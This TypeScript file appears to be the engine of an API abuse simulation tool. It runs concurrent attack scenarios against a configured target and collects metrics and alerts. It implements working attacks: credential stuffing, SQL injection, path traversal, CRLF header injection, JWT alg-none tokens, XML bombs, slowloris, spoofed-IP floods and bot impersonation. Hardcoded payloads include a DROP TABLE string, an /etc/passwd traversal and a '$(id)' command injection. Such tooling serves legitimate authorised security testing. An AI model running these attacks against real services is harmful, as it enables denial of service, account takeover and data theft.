import { fetch, Agent } from 'undici';
import { v4 as uuidv4 } from 'uuid';
import pino from 'pino';
import type {
  AttackScenario,
  AttackConfig,
  TargetConfig,
  AttackType,
  RequestRecord,
  LiveMetrics,
  WorkerState,
  ScenarioRunState,
  AttackStatus,
} from '@api-abuse/shared';
import { eventBus } from '../events/eventBus';
import { RequestRepo, MetricsRepo, AlertRuleRepo, AlertRepo, ScenarioRepo } from '../db/repositories';
import {
  getBuiltinWordlist,
  JWT_ATTACK_PAYLOADS,
  XML_BOMB,
  HEADER_INJECTION_PAYLOADS,
  PARAM_POLLUTION_TEMPLATES,
} from './wordlists';

const logger = pino({ name: 'engine' });

// ============================================================
// PERCENTILE CALCULATION
// ============================================================
function percentile(sortedArr: number[], p: number): number {
  if (sortedArr.length === 0) return 0;
  const idx = Math.ceil((p / 100) * sortedArr.length) - 1;
  return sortedArr[Math.max(0, Math.min(idx, sortedArr.length - 1))];
}

// ============================================================
// PAYLOAD GENERATOR
// ============================================================
class PayloadGenerator {
  private wordlistCache: Map<string, string[]> = new Map();
  private wordlistIndex: Map<string, number> = new Map();

  generateValue(varConfig: { type: string; value?: string; min?: number; max?: number; pattern?: string; wordlistId?: string }): string {
    switch (varConfig.type) {
      case 'static':
        return varConfig.value ?? '';
      case 'random_string':
        return Math.random().toString(36).substring(2, (varConfig.max ?? 12) + 2);
      case 'random_int':
        return String(Math.floor(Math.random() * ((varConfig.max ?? 1000) - (varConfig.min ?? 0))) + (varConfig.min ?? 0));
      case 'uuid':
        return uuidv4();
      case 'email':
        return `user_${Math.random().toString(36).substring(2, 8)}@test.com`;
      case 'ip':
        return `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
      case 'wordlist': {
        const id = varConfig.wordlistId ?? '';
        const list = this.getWordlist(id);
        const idx = (this.wordlistIndex.get(id) ?? 0) % list.length;
        this.wordlistIndex.set(id, idx + 1);
        return list[idx] ?? '';
      }
      default:
        return varConfig.value ?? '';
    }
  }

  private getWordlist(id: string): string[] {
    if (this.wordlistCache.has(id)) return this.wordlistCache.get(id)!;
    const data = getBuiltinWordlist(id.replace('builtin:', '').replace('wl-', '').replace('-', '_').replace(/-/g, '_'));
    // Try common name mappings
    const name = id.replace('builtin:', '');
    const wl = getBuiltinWordlist(name) || getBuiltinWordlist(name.replace(/-/g, '_')) || ['test'];
    this.wordlistCache.set(id, wl.length > 0 ? wl : data.length > 0 ? data : ['test']);
    return this.wordlistCache.get(id)!;
  }

  renderTemplate(template: string, vars: Record<string, { type: string; value?: string; min?: number; max?: number }> = {}): string {
    return template.replace(/\{\{(\w+)\}\}/g, (_, key) => {
      const varConf = vars[key];
      if (varConf) return this.generateValue(varConf);
      return `{{${key}}}`;
    });
  }
}

// ============================================================
// ATTACK STRATEGY FACTORY
// ============================================================
function buildAttackStrategy(attackType: AttackType, config: AttackConfig, target: TargetConfig) {
  const gen = new PayloadGenerator();

  return {
    prepareRequest(): { url: string; method: string; headers: Record<string, string>; body?: string } {
      const baseHeaders: Record<string, string> = {
        'User-Agent': randomUserAgent(),
        'Accept': 'application/json, text/html, */*',
        ...target.headers,
      };

      // Auth
      if (target.auth.type === 'bearer' && target.auth.token) {
        baseHeaders['Authorization'] = `Bearer ${target.auth.token}`;
      } else if (target.auth.type === 'basic' && target.auth.username) {
        const creds = Buffer.from(`${target.auth.username}:${target.auth.password ?? ''}`).toString('base64');
        baseHeaders['Authorization'] = `Basic ${creds}`;
      } else if (target.auth.type === 'apikey' && target.auth.apiKeyHeader) {
        baseHeaders[target.auth.apiKeyHeader] = target.auth.apiKeyValue ?? '';
      }

      let url = `${target.baseUrl}${target.path}`;
      let body: string | undefined;
      const headers = { ...baseHeaders };

      switch (attackType) {
        case 'rate_limit_exhaustion':
          headers['X-Request-ID'] = uuidv4();
          headers['X-Forwarded-For'] = gen.generateValue({ type: 'ip' });
          break;

        case 'credential_stuffing': {
          const username = gen.generateValue({ type: 'wordlist', wordlistId: 'builtin:usernames-common' });
          const password = gen.generateValue({ type: 'wordlist', wordlistId: 'builtin:passwords-top1k' });
          headers['Content-Type'] = 'application/json';
          body = JSON.stringify({ username, password, email: gen.generateValue({ type: 'email' }) });
          break;
        }

        case 'sql_injection': {
          const payload = gen.generateValue({ type: 'wordlist', wordlistId: 'builtin:sqli-basic' });
          if (target.method === 'GET') {
            url += (url.includes('?') ? '&' : '?') + `q=${encodeURIComponent(payload)}&id=${encodeURIComponent(payload)}`;
          } else {
            headers['Content-Type'] = 'application/json';
            body = JSON.stringify({ query: payload, id: payload, search: payload, filter: payload });
          }
          break;
        }

        case 'path_traversal': {
          const traversal = gen.generateValue({ type: 'wordlist', wordlistId: 'builtin:paths-common' });
          url = `${target.baseUrl}/${traversal}`;
          break;
        }

        case 'header_injection': {
          const injPayload = HEADER_INJECTION_PAYLOADS[Math.floor(Math.random() * HEADER_INJECTION_PAYLOADS.length)];
          headers['X-Custom-Header'] = injPayload;
          headers['X-Forwarded-Host'] = injPayload;
          headers['X-Real-IP'] = `127.0.0.1\r\nX-Injected: true`;
          break;
        }

        case 'payload_fuzzing': {
          const fuzzedBody = generateFuzzedBody();
          headers['Content-Type'] = 'application/json';
          body = fuzzedBody;
          break;
        }

        case 'jwt_manipulation': {
          const jwtPayload = Object.values(JWT_ATTACK_PAYLOADS)[Math.floor(Math.random() * 3)];
          const token = typeof jwtPayload === 'string' ? jwtPayload : JWT_ATTACK_PAYLOADS.algNone;
          headers['Authorization'] = `Bearer ${token}`;
          break;
        }

        case 'xml_bomb': {
          headers['Content-Type'] = 'application/xml';
          body = XML_BOMB;
          break;
        }

        case 'parameter_pollution': {
          const tmpl = PARAM_POLLUTION_TEMPLATES[Math.floor(Math.random() * PARAM_POLLUTION_TEMPLATES.length)];
          const qs = tmpl('role', 'user');
          url += (url.includes('?') ? '&' : '?') + qs;
          break;
        }

        case 'business_logic_abuse': {
          headers['Content-Type'] = 'application/json';
          body = JSON.stringify(generateBusinessLogicAbuse());
          break;
        }

        case 'scraping': {
          headers['User-Agent'] = randomBotUserAgent();
          headers['Accept'] = 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8';
          headers['Accept-Language'] = 'en-US,en;q=0.5';
          break;
        }

        case 'bot_simulation': {
          const botProfile = randomBotProfile();
          Object.assign(headers, botProfile.headers);
          break;
        }

        case 'replay_attack': {
          // Simulate replaying a captured request with same headers
          headers['X-Request-Timestamp'] = new Date(Date.now() - 3600000).toISOString(); // 1 hour ago
          headers['X-Nonce'] = 'replayed-nonce-12345';
          headers['X-Signature'] = 'replayed-signature-abcdef';
          break;
        }

        case 'distributed_flood':
          headers['X-Forwarded-For'] = Array.from({ length: 3 }, () => gen.generateValue({ type: 'ip' })).join(', ');
          headers['X-Real-IP'] = gen.generateValue({ type: 'ip' });
          headers['X-Originating-IP'] = gen.generateValue({ type: 'ip' });
          headers['X-Remote-IP'] = gen.generateValue({ type: 'ip' });
          headers['X-Client-IP'] = gen.generateValue({ type: 'ip' });
          break;

        case 'slowloris': {
          // Partial headers to keep connection open
          headers['Content-Length'] = '10000';
          headers['Content-Type'] = 'application/x-www-form-urlencoded';
          body = 'X-a: '; // Intentionally incomplete
          break;
        }
      }

      // Override with custom payload template if provided
      if (config.payloadTemplates && config.payloadTemplates.length > 0) {
        const tpl = config.payloadTemplates[Math.floor(Math.random() * config.payloadTemplates.length)];
        const rendered = gen.renderTemplate(tpl.template, tpl.variables as any);
        if (tpl.type === 'body') {
          body = rendered;
        } else if (tpl.type === 'query') {
          url += (url.includes('?') ? '&' : '?') + rendered;
        }
      }

      return { url, method: target.method, headers, body };
    },
  };
}

// ============================================================
// SCENARIO RUNNER
// ============================================================
export class ScenarioRunner {
  private state: Map<string, ScenarioRunState> = new Map();
  private abortControllers: Map<string, AbortController> = new Map();
  private metricsBuffer: Map<string, RequestRecord[]> = new Map();
  private requestBuffers: Map<string, Omit<RequestRecord, 'id'>[]> = new Map();
  private flushIntervals: Map<string, NodeJS.Timeout> = new Map();
  private metricsBuckets: Map<string, Map<string, number[]>> = new Map(); // scenarioId -> bucketKey -> latencies

  async start(scenario: AttackScenario): Promise<void> {
    const { id } = scenario;
    if (this.state.has(id) && this.state.get(id)!.status === 'running') {
      throw new Error(`Scenario ${id} is already running`);
    }

    const abortController = new AbortController();
    this.abortControllers.set(id, abortController);
    this.requestBuffers.set(id, []);

    const runState: ScenarioRunState = {
      scenarioId: id,
      status: 'running',
      startTime: new Date().toISOString(),
      elapsedSeconds: 0,
      workers: [],
      metrics: {
        totalRequests: 0,
        requestsPerSecond: 0,
        successRate: 0,
        avgResponseTimeMs: 0,
        activeWorkers: 0,
        queueDepth: 0,
        errorRate: 0,
        blockedRate: 0,
        p99LatencyMs: 0,
        bytesTransferred: 0,
      },
    };
    this.state.set(id, runState);

    // Update DB status
    ScenarioRepo.update(id, {});

    eventBus.emitEvent('scenario_started', { scenarioId: id, data: { scenarioName: scenario.name } });
    logger.info({ scenarioId: id }, 'Scenario started');

    // Start flush interval for batching DB writes
    const flushInterval = setInterval(() => this.flushRequestBuffer(id), 2000);
    this.flushIntervals.set(id, flushInterval);

    // Start metrics aggregation interval
    const metricsInterval = setInterval(() => this.aggregateMetrics(id), 5000);

    // Start workers
    const workerCount = scenario.attackConfig.concurrentWorkers;
    const workerPromises: Promise<void>[] = [];

    for (let i = 0; i < workerCount; i++) {
      const worker: WorkerState = {
        workerId: uuidv4(),
        scenarioId: id,
        index: i,
        status: 'idle',
        requestCount: 0,
        errorCount: 0,
        currentRps: 0,
      };
      runState.workers.push(worker);

      eventBus.emitEvent('worker_spawned', {
        scenarioId: id,
        data: { workerIndex: i, workerId: worker.workerId },
      });

      workerPromises.push(
        this.runWorker(scenario, worker, abortController.signal)
          .catch((err) => {
            logger.error({ err, scenarioId: id, workerIndex: i }, 'Worker error');
            worker.status = 'error';
          })
      );

      // Stagger worker start
      if (scenario.attackConfig.rampUpSeconds && scenario.attackConfig.rampUpSeconds > 0) {
        const staggerMs = (scenario.attackConfig.rampUpSeconds * 1000) / workerCount;
        await sleep(staggerMs);
      }
    }

    // Wait for all workers or abort
    try {
      await Promise.all(workerPromises);
    } finally {
      clearInterval(flushInterval);
      clearInterval(metricsInterval);
      await this.flushRequestBuffer(id);
      await this.aggregateMetrics(id);

      const finalState = this.state.get(id);
      if (finalState && finalState.status !== 'aborted') {
        finalState.status = 'completed';
        this.state.set(id, finalState);
      }

      eventBus.emitEvent('scenario_completed', {
        scenarioId: id,
        data: { metrics: finalState?.metrics },
      });

      logger.info({ scenarioId: id }, 'Scenario completed');
    }
  }

  private async runWorker(
    scenario: AttackScenario,
    worker: WorkerState,
    signal: AbortSignal
  ): Promise<void> {
    const { attackConfig, targetConfig } = scenario;
    const strategy = buildAttackStrategy(scenario.attackType, attackConfig, targetConfig);
    const agent = new Agent({ connectTimeout: targetConfig.timeout ?? 10000 });

    let sequenceNumber = 0;
    const requestsPerWorker = attackConfig.maxRequests
      ? Math.ceil(attackConfig.maxRequests / attackConfig.concurrentWorkers)
      : Infinity;
    const durationMs = attackConfig.duration ? attackConfig.duration * 1000 : Infinity;
    const startTime = Date.now();
    const rpsLimit = attackConfig.requestsPerSecond ?? Infinity;
    const intervalMs = rpsLimit === Infinity ? 0 : (1000 / rpsLimit) * attackConfig.concurrentWorkers;

    // Rolling window for RPS calculation
    const requestTimestamps: number[] = [];

    worker.status = 'busy';

    while (!signal.aborted) {
      // Check termination conditions
      if (Date.now() - startTime > durationMs) break;
      if (sequenceNumber >= requestsPerWorker) break;

      const state = this.state.get(scenario.id);
      if (!state || state.status === 'paused') {
        await sleep(500);
        continue;
      }
      if (state.status === 'aborted') break;

      const req = strategy.prepareRequest();

      // Add jitter
      if (attackConfig.jitter && attackConfig.jitter > 0) {
        const jitterMs = Math.random() * attackConfig.jitter * intervalMs;
        await sleep(jitterMs);
      }

      const requestStart = Date.now();
      let record: Omit<RequestRecord, 'id'>;

      try {
        const bytesSent = Buffer.byteLength(
          [
            ...Object.entries(req.headers).map(([k, v]) => `${k}: ${v}`),
            req.body ?? '',
          ].join('\n')
        );

        const response = await fetch(req.url, {
          method: req.method,
          headers: req.headers,
          body: req.body,
          signal: signal as any,
          dispatcher: agent,
        });

        const responseTimeMs = Date.now() - requestStart;
        const responseBody = await response.text().catch(() => '');
        const bytesReceived = Buffer.byteLength(responseBody);
        const responseHeaders: Record<string, string> = {};
        response.headers.forEach((v, k) => { responseHeaders[k] = v; });

        const isBlocked = response.status === 403 || response.status === 401;
        const isRateLimited = response.status === 429 || (response.headers.get('retry-after') !== null && response.status >= 400);

        record = {
          scenarioId: scenario.id,
          workerIndex: worker.index,
          sequenceNumber: sequenceNumber++,
          timestamp: new Date().toISOString(),
          method: req.method as any,
          url: req.url,
          requestHeaders: req.headers,
          requestBody: req.body,
          responseStatus: response.status,
          responseHeaders,
          responseBody: responseBody.substring(0, 1000), // Truncate
          responseTimeMs,
          bytesSent,
          bytesReceived,
          blocked: isBlocked,
          rateLimited: isRateLimited,
          tags: [scenario.attackType],
        };

        worker.requestCount++;

        // Update live metrics
        const runState = this.state.get(scenario.id)!;
        runState.metrics.totalRequests++;
        runState.metrics.bytesTransferred += bytesReceived + bytesSent;

        if (response.status >= 200 && response.status < 400) {
          runState.metrics.successRate =
            (runState.metrics.successRate * (runState.metrics.totalRequests - 1) + 1) / runState.metrics.totalRequests;
        }

        if (isRateLimited) {
          runState.metrics.blockedRate =
            (runState.metrics.blockedRate * (runState.metrics.totalRequests - 1) + 1) / runState.metrics.totalRequests;

          eventBus.emitEvent('rate_limit_detected', {
            scenarioId: scenario.id,
            data: { url: req.url, status: response.status, retryAfter: response.headers.get('retry-after') },
          });
        }

        if (isBlocked) {
          eventBus.emitEvent('block_detected', {
            scenarioId: scenario.id,
            data: { url: req.url, status: response.status },
          });
        }

        // Update RPS
        const now = Date.now();
        requestTimestamps.push(now);
        while (requestTimestamps[0] < now - 5000) requestTimestamps.shift();
        worker.currentRps = requestTimestamps.length / 5;

        // Update avg response time
        runState.metrics.avgResponseTimeMs =
          (runState.metrics.avgResponseTimeMs * (runState.metrics.totalRequests - 1) + responseTimeMs) /
          runState.metrics.totalRequests;

        // Emit request_completed event (throttled - every 10 requests)
        if (sequenceNumber % 10 === 0) {
          eventBus.emitEvent('request_completed', {
            scenarioId: scenario.id,
            data: {
              status: response.status,
              responseTimeMs,
              blocked: isBlocked,
              rateLimited: isRateLimited,
              workerIndex: worker.index,
            },
          });
        }

        // Emit metrics update every 50 requests
        if (sequenceNumber % 50 === 0) {
          eventBus.emitEvent('metrics_update', {
            scenarioId: scenario.id,
            data: runState.metrics as unknown as Record<string, unknown>,
          });
        }

      } catch (err: any) {
        if (signal.aborted) break;

        const responseTimeMs = Date.now() - requestStart;
        worker.errorCount++;

        record = {
          scenarioId: scenario.id,
          workerIndex: worker.index,
          sequenceNumber: sequenceNumber++,
          timestamp: new Date().toISOString(),
          method: req.method as any,
          url: req.url,
          requestHeaders: req.headers,
          requestBody: req.body,
          responseTimeMs,
          bytesSent: 0,
          bytesReceived: 0,
          error: err.message ?? 'Unknown error',
          blocked: false,
          rateLimited: false,
          tags: [scenario.attackType, 'error'],
        };

        const runState = this.state.get(scenario.id);
        if (runState) {
          runState.metrics.totalRequests++;
          runState.metrics.errorRate =
            (runState.metrics.errorRate * (runState.metrics.totalRequests - 1) + 1) / runState.metrics.totalRequests;
        }
      }

      // Buffer the record
      const buffer = this.requestBuffers.get(scenario.id) ?? [];
      buffer.push(record!);
      this.requestBuffers.set(scenario.id, buffer);

      // Rate limiting delay
      if (intervalMs > 0) {
        await sleep(intervalMs);
      }

      // Worker delay
      if (attackConfig.workerDelayMs && attackConfig.workerDelayMs > 0) {
        await sleep(attackConfig.workerDelayMs + Math.random() * 50);
      }
    }

    worker.status = 'stopped';
    eventBus.emitEvent('worker_died', {
      scenarioId: scenario.id,
      data: { workerIndex: worker.index, requestCount: worker.requestCount, errorCount: worker.errorCount },
    });
  }

  private async flushRequestBuffer(scenarioId: string): Promise<void> {
    const buffer = this.requestBuffers.get(scenarioId) ?? [];
    if (buffer.length === 0) return;

    const toFlush = buffer.splice(0, buffer.length);
    this.requestBuffers.set(scenarioId, []);

    try {
      RequestRepo.insertBatch(toFlush);
    } catch (err) {
      logger.error({ err, scenarioId }, 'Failed to flush request buffer');
    }
  }

  private async aggregateMetrics(scenarioId: string): Promise<void> {
    const now = new Date();
    const windowEnd = now.toISOString();
    const windowStart = new Date(now.getTime() - 5000).toISOString();

    try {
      // Fetch recent records for this window
      const records = RequestRepo.getRecentByScenario(scenarioId, 500);
      const windowRecords = records.filter(
        (r) => r.timestamp >= windowStart && r.timestamp <= windowEnd
      );

      if (windowRecords.length === 0) return;

      const latencies = windowRecords.map((r) => r.responseTimeMs).sort((a, b) => a - b);
      const statusDist: Record<string, number> = {};
      const errorDist: Record<string, number> = {};

      let successCount = 0;
      let errorCount = 0;
      let blockedCount = 0;
      let rateLimitedCount = 0;
      let bytesTotal = 0;

      for (const r of windowRecords) {
        const status = String(r.responseStatus ?? 'error');
        statusDist[status] = (statusDist[status] ?? 0) + 1;

        if (r.error) errorDist[r.error.substring(0, 50)] = (errorDist[r.error.substring(0, 50)] ?? 0) + 1;
        if (r.responseStatus && r.responseStatus >= 200 && r.responseStatus < 400) successCount++;
        if (r.responseStatus && r.responseStatus >= 400) errorCount++;
        if (r.blocked) blockedCount++;
        if (r.rateLimited) rateLimitedCount++;
        bytesTotal += r.bytesSent + r.bytesReceived;
      }

      const total = windowRecords.length;
      const durationSec = 5;

      MetricsRepo.insert({
        scenarioId,
        windowStart,
        windowEnd,
        totalRequests: total,
        successCount,
        errorCount,
        blockedCount,
        rateLimitedCount,
        avgResponseTimeMs: latencies.reduce((a, b) => a + b, 0) / (latencies.length || 1),
        p50ResponseTimeMs: percentile(latencies, 50),
        p95ResponseTimeMs: percentile(latencies, 95),
        p99ResponseTimeMs: percentile(latencies, 99),
        minResponseTimeMs: latencies[0] ?? 0,
        maxResponseTimeMs: latencies[latencies.length - 1] ?? 0,
        requestsPerSecond: total / durationSec,
        bytesTransferred: bytesTotal,
        statusCodeDistribution: statusDist,
        errorDistribution: errorDist,
      });

      // Check alert rules
      await this.checkAlerts(scenarioId, {
        errorRate: errorCount / total,
        successRate: successCount / total,
        blockedRate: blockedCount / total,
        rateLimitRate: rateLimitedCount / total,
        requestsPerSecond: total / durationSec,
        responseTimeP95: percentile(latencies, 95),
      });

    } catch (err) {
      logger.error({ err, scenarioId }, 'Failed to aggregate metrics');
    }
  }

  private async checkAlerts(
    scenarioId: string,
    metrics: {
      errorRate: number;
      successRate: number;
      blockedRate: number;
      rateLimitRate: number;
      requestsPerSecond: number;
      responseTimeP95: number;
    }
  ): Promise<void> {
    const rules = AlertRuleRepo.list().filter((r) => r.enabled);
    const now = new Date();

    for (const rule of rules) {
      // Check cooldown
      if (rule.lastTriggered) {
        const lastMs = new Date(rule.lastTriggered).getTime();
        if (now.getTime() - lastMs < rule.cooldownSeconds * 1000) continue;
      }

      let currentValue: number;
      switch (rule.metric) {
        case 'error_rate': currentValue = metrics.errorRate; break;
        case 'success_rate': currentValue = metrics.successRate; break;
        case 'blocked_rate': currentValue = metrics.blockedRate; break;
        case 'rate_limit_rate': currentValue = metrics.rateLimitRate; break;
        case 'requests_per_second': currentValue = metrics.requestsPerSecond; break;
        case 'response_time_p95': currentValue = metrics.responseTimeP95; break;
        default: continue;
      }

      const triggered = evaluateOperator(rule.operator, currentValue, rule.threshold);
      if (!triggered) continue;

      const alert = AlertRepo.create({
        ruleId: rule.id,
        ruleName: rule.name,
        scenarioId,
        severity: rule.severity,
        message: `${rule.name}: ${rule.metric} is ${currentValue.toFixed(3)} (threshold: ${rule.operator} ${rule.threshold})`,
        metric: rule.metric,
        currentValue,
        threshold: rule.threshold,
      });

      AlertRuleRepo.recordTrigger(rule.id);

      eventBus.emitEvent('alert_triggered', {
        scenarioId,
        data: alert as unknown as Record<string, unknown>,
      });

      logger.warn({ alert }, 'Alert triggered');

      // Execute alert actions
      for (const action of rule.actions) {
        if (action.type === 'pause_scenario') {
          this.pause(scenarioId);
        } else if (action.type === 'stop_campaign') {
          this.stop(scenarioId);
        }
      }
    }
  }

  pause(scenarioId: string): void {
    const state = this.state.get(scenarioId);
    if (state && state.status === 'running') {
      state.status = 'paused';
      eventBus.emitEvent('scenario_paused', { scenarioId, data: {} });
      logger.info({ scenarioId }, 'Scenario paused');
    }
  }

  resume(scenarioId: string): void {
    const state = this.state.get(scenarioId);
    if (state && state.status === 'paused') {
      state.status = 'running';
      eventBus.emitEvent('scenario_resumed', { scenarioId, data: {} });
      logger.info({ scenarioId }, 'Scenario resumed');
    }
  }

  stop(scenarioId: string): void {
    const state = this.state.get(scenarioId);
    const abortController = this.abortControllers.get(scenarioId);

    if (state) {
      state.status = 'aborted';
    }
    if (abortController) {
      abortController.abort();
    }

    const flushInterval = this.flushIntervals.get(scenarioId);
    if (flushInterval) {
      clearInterval(flushInterval);
      this.flushIntervals.delete(scenarioId);
    }

    eventBus.emitEvent('scenario_aborted', { scenarioId, data: {} });
    logger.info({ scenarioId }, 'Scenario stopped');
  }

  clearState(scenarioId: string): void {
    this.state.delete(scenarioId);
    this.abortControllers.delete(scenarioId);
    this.metricsBuffer.delete(scenarioId);
    this.requestBuffers.delete(scenarioId);
    this.metricsBuckets.delete(scenarioId);
  }

  async shutdown(): Promise<void> {
    logger.info('ScenarioRunner shutting down — stopping all active scenarios and flushing buffers');

    // Abort all running workers
    for (const [scenarioId, controller] of this.abortControllers) {
      try { controller.abort(); } catch { /* ignore */ }
      const state = this.state.get(scenarioId);
      if (state) state.status = 'aborted';
    }

    // Clear all flush intervals
    for (const [scenarioId, interval] of this.flushIntervals) {
      clearInterval(interval);
      this.flushIntervals.delete(scenarioId);
    }

    // Flush all pending request buffers to DB
    const flushPromises: Promise<void>[] = [];
    for (const scenarioId of this.requestBuffers.keys()) {
      flushPromises.push(this.flushRequestBuffer(scenarioId));
    }
    await Promise.allSettled(flushPromises);

    logger.info('ScenarioRunner shutdown complete');
  }

  getState(scenarioId: string): ScenarioRunState | null {
    return this.state.get(scenarioId) ?? null;
  }

  getAllStates(): ScenarioRunState[] {
    return Array.from(this.state.values());
  }

  getActiveScenarioIds(): string[] {
    return Array.from(this.state.entries())
      .filter(([, s]) => s.status === 'running' || s.status === 'paused')
      .map(([id]) => id);
  }
}

export const scenarioRunner = new ScenarioRunner();

// ============================================================
// HELPERS
// ============================================================
function sleep(ms: number): Promise<void> {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function evaluateOperator(op: string, value: number, threshold: number): boolean {
  switch (op) {
    case 'gt': return value > threshold;
    case 'lt': return value < threshold;
    case 'gte': return value >= threshold;
    case 'lte': return value <= threshold;
    case 'eq': return value === threshold;
    case 'neq': return value !== threshold;
    default: return false;
  }
}

const USER_AGENTS = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/121.0.0.0 Safari/537.36',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/121.0.0.0 Safari/537.36',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148 Safari/604.1',
  'Mozilla/5.0 (iPad; CPU OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148 Safari/604.1',
  'PostmanRuntime/7.36.0',
  'python-requests/2.31.0',
  'Go-http-client/1.1',
  'curl/8.5.0',
  'axios/1.6.0',
];

function randomUserAgent(): string {
  return USER_AGENTS[Math.floor(Math.random() * USER_AGENTS.length)];
}

const BOT_UAS = [
  'Googlebot/2.1 (+http://www.google.com/bot.html)',
  'Bingbot/2.0; +http://www.bing.com/bingbot.htm',
  'Scrapy/2.11.0 (+https://scrapy.org)',
  'python-scrapy/2.11',
  'DataMiner/1.0',
  'HTTrack Website Copier/3.49-2',
  'masscan/1.3 (https://github.com/robertdavidgraham/masscan)',
  'zgrab/0.x (https://github.com/zmap/zgrab2)',
];

function randomBotUserAgent(): string {
  return BOT_UAS[Math.floor(Math.random() * BOT_UAS.length)];
}

function randomBotProfile(): { headers: Record<string, string> } {
  const profiles: { headers: Record<string, string> }[] = [
    { headers: { 'User-Agent': randomBotUserAgent(), 'X-Automated': '1' } },
    { headers: { 'User-Agent': 'python-requests/2.31.0', 'X-Requested-With': 'XMLHttpRequest' } },
    { headers: { 'User-Agent': 'curl/8.5.0', 'Accept': '*/*' } },
  ];
  return profiles[Math.floor(Math.random() * profiles.length)];
}

function generateFuzzedBody(): string {
  const types = ['null', 'overflow', 'special', 'nested', 'array', 'unicode'];
  const type = types[Math.floor(Math.random() * types.length)];

  switch (type) {
    case 'null':
      return JSON.stringify({ id: null, name: null, email: null, data: null });
    case 'overflow':
      return JSON.stringify({ id: 9999999999999999, name: 'A'.repeat(10000), data: 'X'.repeat(65536) });
    case 'special':
      return JSON.stringify({ name: "'; DROP TABLE users;--", path: '../../../etc/passwd', cmd: '$(id)' });
    case 'nested':
      return JSON.stringify({ a: { b: { c: { d: { e: { f: { g: 'deep' } } } } } } });
    case 'array':
      return JSON.stringify({ ids: Array.from({ length: 1000 }, (_, i) => i) });
    case 'unicode':
      return JSON.stringify({ name: '\u0000\u001f\uffff\ud800', data: '𝕳𝖊𝖑𝖑𝖔' });
    default:
      return '{}';
  }
}

function generateBusinessLogicAbuse(): Record<string, unknown> {
  const abuses = [
    { quantity: -1, price: -99.99 },
    { quantity: 0, price: 0 },
    { discount: 100, quantity: 1000000 },
    { couponCode: 'ADMIN_OVERRIDE', applyMultiple: true },
    { price: 0.01, quantity: 1 },
    { userId: 'other_user_id', action: 'transfer' },
    { role: 'admin', permissions: ['*'] },
    { amount: -1000, type: 'refund' },
  ];
  return abuses[Math.floor(Math.random() * abuses.length)];
}
